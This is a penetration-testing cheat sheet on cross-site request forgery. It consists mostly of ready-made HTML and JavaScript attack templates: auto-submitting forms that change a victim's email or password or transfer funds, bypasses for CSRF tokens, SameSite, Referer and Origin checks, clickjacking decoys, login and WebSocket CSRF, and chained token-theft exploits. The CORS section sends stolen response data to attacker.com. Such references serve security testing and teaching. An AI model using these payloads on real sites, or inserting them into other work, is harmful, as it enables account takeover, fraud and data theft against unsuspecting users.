# Cross-Site Request Forgery (CSRF)

> Cross-Site Request Forgery (CSRF) is an attack that forces authenticated users to submit unintended requests to a web application. By exploiting the browser's automatic inclusion of credentials (cookies, HTTP authentication), an attacker can trick a victim into performing state-changing actions such as transferring funds, changing email addresses, or modifying account settings without their knowledge.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
* [HTML GET-Based CSRF](#html-get-based-csrf)
* [HTML POST-Based CSRF](#html-post-based-csrf)
* [JSON CSRF](#json-csrf)
* [Multipart Form CSRF](#multipart-form-csrf)
* [CSRF Token Bypass Techniques](#csrf-token-bypass-techniques)
    * [Token Removal](#token-removal)
    * [Token Reuse](#token-reuse)
    * [Token Switching](#token-switching)
    * [Predictable Tokens](#predictable-tokens)
    * [Token in Cookie (Double Submit)](#token-in-cookie-double-submit)
    * [Token Leakage via Referer](#token-leakage-via-referer)
    * [Method Override](#method-override)
    * [Content-Type Manipulation](#content-type-manipulation)
* [SameSite Cookie Bypass](#samesite-cookie-bypass)
* [Referer and Origin Header Bypass](#referer-and-origin-header-bypass)
* [CORS-Based CSRF](#cors-based-csrf)
* [Clickjacking as CSRF Vector](#clickjacking-as-csrf-vector)
* [Login CSRF](#login-csrf)
* [WebSocket CSRF](#websocket-csrf)
* [CSRF via Subdomain Takeover](#csrf-via-subdomain-takeover)
* [Exploitation Templates](#exploitation-templates)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [Burp Suite](https://portswigger.net/burp) | Generate CSRF PoC from intercepted requests (right-click → Engagement tools → Generate CSRF PoC) |
| [OWASP ZAP](https://www.zaproxy.org/) | Automated CSRF detection and PoC generation |
| [XSRFProbe](https://github.com/0xInfection/XSRFProbe) | Advanced CSRF audit and exploitation toolkit |
| [Bolt](https://github.com/s0md3v/Bolt) | CSRF scanner with token analysis |
| [CSRFMap](https://github.com/AhmedSakrr/CSRFMap) | Automated CSRF detection |

## Methodology

1. Identify state-changing actions (password change, email update, fund transfer, settings modification)
2. Analyze the request: determine method (GET/POST/PUT), content type, and authentication mechanism
3. Check for CSRF tokens: look for hidden form fields, custom headers, double-submit cookies
4. Test token validation: try removing the token, using a blank value, reusing old tokens, changing method
5. Check SameSite cookie attribute: `None`, `Lax`, or `Strict`
6. Inspect Referer/Origin validation: test blank, partial, subdomain bypasses
7. Build and deliver the PoC exploit page

```ps1
# Check for CSRF protections in a request
curl -v -X POST https://target.com/api/change-email \
  -H "Cookie: session=abc123" \
  -d "email=attacker@evil.com"

# Check if token is validated
curl -v -X POST https://target.com/api/change-email \
  -H "Cookie: session=abc123" \
  -d "email=attacker@evil.com&csrf_token="

# Check SameSite cookie attribute
curl -sI https://target.com | grep -i set-cookie
```

## HTML GET-Based CSRF

GET-based CSRF is the simplest form — the action is triggered by loading a URL.

```html
<!-- Image tag (fires automatically) -->
<img src="https://target.com/api/transfer?to=attacker&amount=10000" style="display:none">

<!-- Hidden iframe -->
<iframe src="https://target.com/api/delete-account?confirm=true" style="display:none"></iframe>

<!-- Auto-redirect -->
<meta http-equiv="refresh" content="0;url=https://target.com/api/change-role?user=victim&role=guest">

<!-- CSS background (loads automatically) -->
<style>
  body { background: url('https://target.com/api/transfer?to=attacker&amount=10000'); }
</style>

<!-- Link (requires click) -->
<a href="https://target.com/api/transfer?to=attacker&amount=10000">Click for a prize!</a>
```

## HTML POST-Based CSRF

```html
<!-- Auto-submitting form -->
<html>
<body>
<form id="csrf" action="https://target.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="confirm" value="true">
</form>
<script>document.getElementById('csrf').submit();</script>
</body>
</html>

<!-- Multiple parameters -->
<form id="csrf" action="https://target.com/api/transfer" method="POST">
  <input type="hidden" name="to_account" value="ATTACKER-ACCT">
  <input type="hidden" name="amount" value="50000">
  <input type="hidden" name="currency" value="USD">
  <input type="hidden" name="memo" value="invoice payment">
</form>
<script>document.getElementById('csrf').submit();</script>

<!-- POST via XMLHttpRequest (same-origin or CORS misconfigured) -->
<script>
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "https://target.com/api/change-password", true);
  xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
  xhr.withCredentials = true;
  xhr.send("new_password=hacked123&confirm_password=hacked123");
</script>
```

## JSON CSRF

JSON endpoints require special techniques since HTML forms cannot natively send `application/json`.

```html
<!-- Method 1: Plain text content type with JSON body -->
<form id="csrf" action="https://target.com/api/update-profile" method="POST" enctype="text/plain">
  <input type="hidden" name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
<script>document.getElementById('csrf').submit();</script>
<!-- Sends: {"email":"attacker@evil.com","ignore":"="}  -->

<!-- Method 2: Fetch API (requires CORS misconfiguration) -->
<script>
  fetch('https://target.com/api/update-profile', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({email: 'attacker@evil.com'})
  });
</script>

<!-- Method 3: If server accepts form-urlencoded too -->
<form id="csrf" action="https://target.com/api/update-profile" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>

<!-- Method 4: XHR with text/plain (no preflight) -->
<script>
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "https://target.com/api/update-profile", true);
  xhr.setRequestHeader("Content-Type", "text/plain");
  xhr.withCredentials = true;
  xhr.send('{"email":"attacker@evil.com"}');
</script>

<!-- Method 5: navigator.sendBeacon (fires on page unload) -->
<script>
  navigator.sendBeacon('https://target.com/api/update-profile',
    new Blob(['{"email":"attacker@evil.com"}'], {type: 'text/plain'}));
</script>
```

## Multipart Form CSRF

```html
<!-- File upload CSRF -->
<form id="csrf" action="https://target.com/api/upload-avatar" method="POST" enctype="multipart/form-data">
  <input type="hidden" name="description" value="hacked">
  <input type="file" name="avatar" style="display:none">
</form>
<script>
  var dt = new DataTransfer();
  var f = new File(["malicious content"], "shell.php", {type: "application/x-php"});
  dt.items.add(f);
  document.querySelector('input[type=file]').files = dt.files;
  document.getElementById('csrf').submit();
</script>

<!-- Multipart via fetch -->
<script>
  var fd = new FormData();
  fd.append('email', 'attacker@evil.com');
  fd.append('role', 'admin');
  fetch('https://target.com/api/update-user', {
    method: 'POST',
    credentials: 'include',
    body: fd
  });
</script>
```

## CSRF Token Bypass Techniques

### Token Removal

Simply remove the CSRF token parameter entirely. Many implementations only validate the token if it is present.

```html
<!-- Original request has csrf_token parameter — just omit it -->
<form id="csrf" action="https://target.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <!-- No csrf_token field -->
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Token Reuse

Use a known valid token from another session or a previously captured token.

```html
<!-- Use a token obtained from your own account -->
<form id="csrf" action="https://target.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="csrf_token" value="ATTACKER_KNOWN_TOKEN_HERE">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Token Switching

Use another user's valid token with the victim's session, or swap tokens between different forms.

```ps1
# Tokens not tied to session: any valid token works for any user
# 1. Get a token from your own session
# 2. Use it in the CSRF payload targeting the victim
```

### Predictable Tokens

```ps1
# Check if tokens are predictable
# Collect multiple tokens and analyze:
# - Sequential numbers
# - Timestamp-based
# - MD5/SHA1 of predictable values
# - Static per-user (never rotates)

# Example: token is MD5(username + static_secret)
python3 -c "import hashlib; print(hashlib.md5(b'victim_user' + b'static_secret').hexdigest())"
```

### Token in Cookie (Double Submit)

When the token is sent in both a cookie and a parameter, and the server only compares them:

```html
<!-- If you can set cookies (e.g., via subdomain or CRLF injection) -->
<script>
  document.cookie = "csrf_token=FAKE_VALUE; domain=.target.com; path=/";
</script>
<form id="csrf" action="https://target.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="csrf_token" value="FAKE_VALUE">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Token Leakage via Referer

```ps1
# Token in URL can leak via Referer header to external resources
# Check if CSRF token appears in URL parameters
# GET /settings?csrf_token=abc123
# If page loads external images/scripts, the Referer leaks the token
```

### Method Override

```html
<!-- Change POST to GET (some frameworks ignore method) -->
<img src="https://target.com/api/change-email?email=attacker@evil.com&_method=POST">

<!-- Use X-HTTP-Method-Override (requires CORS or same-origin) -->
<script>
  fetch('https://target.com/api/change-email', {
    method: 'POST',
    credentials: 'include',
    headers: {
      'X-HTTP-Method-Override': 'PUT',
      'Content-Type': 'application/x-www-form-urlencoded'
    },
    body: 'email=attacker@evil.com'
  });
</script>

<!-- Override via parameter -->
<form id="csrf" action="https://target.com/api/change-email?_method=PUT" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Content-Type Manipulation

```ps1
# Server expects application/json but doesn't enforce it
# Send as application/x-www-form-urlencoded (no preflight)
# or text/plain (no preflight)

# Some frameworks parse JSON from form-encoded if keys look like JSON
# email=attacker@evil.com  →  parsed as form data
# {"email":"attacker@evil.com"}  →  parsed as JSON regardless of Content-Type
```

## SameSite Cookie Bypass

| SameSite Value | GET Cross-Site | POST Cross-Site | Notes |
|----------------|---------------|-----------------|-------|
| `None` | Sent | Sent | Requires Secure flag |
| `Lax` | Sent (top-level) | Not sent | Default in modern browsers |
| `Strict` | Not sent | Not sent | Strongest protection |

```html
<!-- SameSite=Lax bypass: GET requests from top-level navigations send cookies -->
<!-- Use window.open or top-level redirect instead of iframe/fetch -->
<script>
  window.open('https://target.com/api/change-email?email=attacker@evil.com');
</script>

<!-- Method override to convert POST action to GET -->
<a href="https://target.com/api/change-email?email=attacker@evil.com&_method=POST">Click here</a>

<!-- SameSite=Lax bypass via client-side redirect on target -->
<!-- If target has an open redirect: -->
<a href="https://target.com/redirect?url=/api/change-email?email=attacker@evil.com">Click</a>

<!-- Popup-based approach (SameSite=Lax, top-level nav) -->
<script>
  var w = window.open('about:blank');
  w.document.write('<form id="csrf" action="https://target.com/api/change-email" method="POST"><input name="email" value="attacker@evil.com"></form><script>document.getElementById("csrf").submit()<\/script>');
</script>

<!-- Recently set cookies (< 2 min) bypass Lax in Chrome -->
<!-- If you can force a re-login or cookie refresh, exploit within 2 min window -->
```

## Referer and Origin Header Bypass

```html
<!-- Remove Referer header entirely -->
<meta name="referrer" content="no-referrer">
<form id="csrf" action="https://target.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>

<!-- Partial Referer match bypass -->
<!-- If server checks: Referer contains "target.com" -->
<!-- Host your exploit on: attacker.com/target.com/exploit.html -->
<!-- Or: target.com.attacker.com/exploit.html -->

<!-- Empty Origin scenarios -->
<!-- Sandboxed iframe sends null Origin -->
<iframe sandbox="allow-scripts allow-forms" srcdoc="
  <form id='csrf' action='https://target.com/api/change-email' method='POST'>
    <input name='email' value='attacker@evil.com'>
  </form>
  <script>document.getElementById('csrf').submit();</script>
"></iframe>

<!-- data: URI sends null Origin -->
<iframe src="data:text/html,<form id='csrf' action='https://target.com/api/change-email' method='POST'><input name='email' value='attacker@evil.com'></form><script>document.getElementById('csrf').submit();</script>">
</iframe>
```

## CORS-Based CSRF

When CORS is misconfigured, full CSRF with response reading becomes possible:

```html
<!-- CORS reflects Origin → full request + response reading -->
<script>
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "https://target.com/api/account-details", true);
  xhr.setRequestHeader("Content-Type", "application/json");
  xhr.withCredentials = true;
  xhr.onload = function() {
    // Can read the response due to CORS misconfiguration
    fetch('https://attacker.com/steal?data=' + btoa(xhr.responseText));
  };
  xhr.send('{"action":"get_details"}');
</script>

<!-- CORS allows null origin -->
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://target.com/api/sensitive-data', {credentials: 'include'})
      .then(r => r.text())
      .then(d => fetch('https://attacker.com/steal?d=' + btoa(d)));
  </script>
"></iframe>
```

## Clickjacking as CSRF Vector

Layer the target page in a transparent iframe over a decoy page:

```html
<html>
<head><title>Win a Prize!</title></head>
<body>
<div style="position:relative">
  <!-- Decoy button the user thinks they're clicking -->
  <button style="position:absolute; top:300px; left:150px; z-index:1; opacity:0.0001">
    Click to claim prize
  </button>

  <!-- Target page in transparent iframe -->
  <iframe src="https://target.com/settings/delete-account"
    style="position:absolute; top:0; left:0; width:600px; height:500px; opacity:0.0001; z-index:2">
  </iframe>

  <!-- Visible decoy content -->
  <h1>Congratulations! You've won!</h1>
  <p>Click the button below to claim your prize:</p>
  <div style="margin-top:280px; margin-left:130px;">
    <button style="padding:15px 30px; font-size:18px; cursor:pointer">🎉 Claim Prize</button>
  </div>
</div>
</body>
</html>
```

## Login CSRF

Force the victim to authenticate as the attacker, then capture the victim's activity:

```html
<!-- Force login as attacker -->
<form id="csrf" action="https://target.com/login" method="POST">
  <input type="hidden" name="username" value="attacker">
  <input type="hidden" name="password" value="attacker_password">
</form>
<script>document.getElementById('csrf').submit();</script>

<!-- Impact: victim is now logged in as attacker -->
<!-- Any data they enter (credit card, address, search queries) is captured -->
```

## WebSocket CSRF

WebSocket handshakes are regular HTTP requests and carry cookies automatically:

```html
<script>
  var ws = new WebSocket('wss://target.com/ws/chat');
  ws.onopen = function() {
    ws.send(JSON.stringify({
      action: 'send_message',
      to: 'admin',
      content: 'Please reset my password to hacked123'
    }));
  };
</script>
```

## CSRF via Subdomain Takeover

If you can take over a subdomain (e.g., `unused.target.com`), you can:

```ps1
# 1. Set cookies for the parent domain
# document.cookie = "csrf_token=FAKE; domain=.target.com"
# → Bypass double-submit cookie CSRF protection

# 2. Bypass SameSite=Lax (same-site, different origin)
# Subdomain is considered same-site, so cookies flow

# 3. Bypass Referer/Origin checks
# Referer: https://unused.target.com/exploit — passes "target.com" checks
```

## Exploitation Templates

### Complete Auto-Submit PoC

```html
<!DOCTYPE html>
<html>
<head><title>Loading...</title></head>
<body>
<h1>Please wait, loading...</h1>
<form id="csrf" action="https://target.com/api/change-email" method="POST" style="display:none">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>
  // Auto-submit after short delay (helps with race conditions)
  setTimeout(function() {
    document.getElementById('csrf').submit();
  }, 500);
</script>
</body>
</html>
```

### Multi-Step CSRF (chained requests)

```html
<script>
  // Step 1: Get a valid CSRF token from the target page
  fetch('https://target.com/settings', {credentials: 'include'})
    .then(r => r.text())
    .then(html => {
      var match = html.match(/csrf_token.*?value="([^"]+)"/);
      var token = match ? match[1] : '';

      // Step 2: Use the token in the CSRF attack
      var form = document.createElement('form');
      form.method = 'POST';
      form.action = 'https://target.com/api/change-email';

      var emailInput = document.createElement('input');
      emailInput.name = 'email';
      emailInput.value = 'attacker@evil.com';
      form.appendChild(emailInput);

      var tokenInput = document.createElement('input');
      tokenInput.name = 'csrf_token';
      tokenInput.value = token;
      form.appendChild(tokenInput);

      document.body.appendChild(form);
      form.submit();
    });
</script>
```

### CSRF + XSS Combo

```html
<!-- Use XSS on the target to bypass all CSRF protections -->
<!-- XSS runs same-origin, so it can read tokens and bypass SameSite -->
<script>
  // Injected via stored XSS on target.com
  fetch('/api/settings', {credentials: 'same-origin'})
    .then(r => r.text())
    .then(html => {
      var token = html.match(/csrf_token.*?value="([^"]+)"/)[1];
      fetch('/api/change-password', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-CSRF-Token': token
        },
        body: JSON.stringify({password: 'hacked123'})
      });
    });
</script>
```

## References

* [PortSwigger - CSRF](https://portswigger.net/web-security/csrf)
* [OWASP - CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
* [PayloadsAllTheThings - CSRF Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSRF%20Injection)
* [HackTricks - CSRF](https://book.hacktricks.xyz/pentesting-web/csrf-cross-site-request-forgery)
* [SameSite Cookies Explained](https://web.dev/samesite-cookies-explained/)
* [Bypassing SameSite Cookie Restrictions](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions)
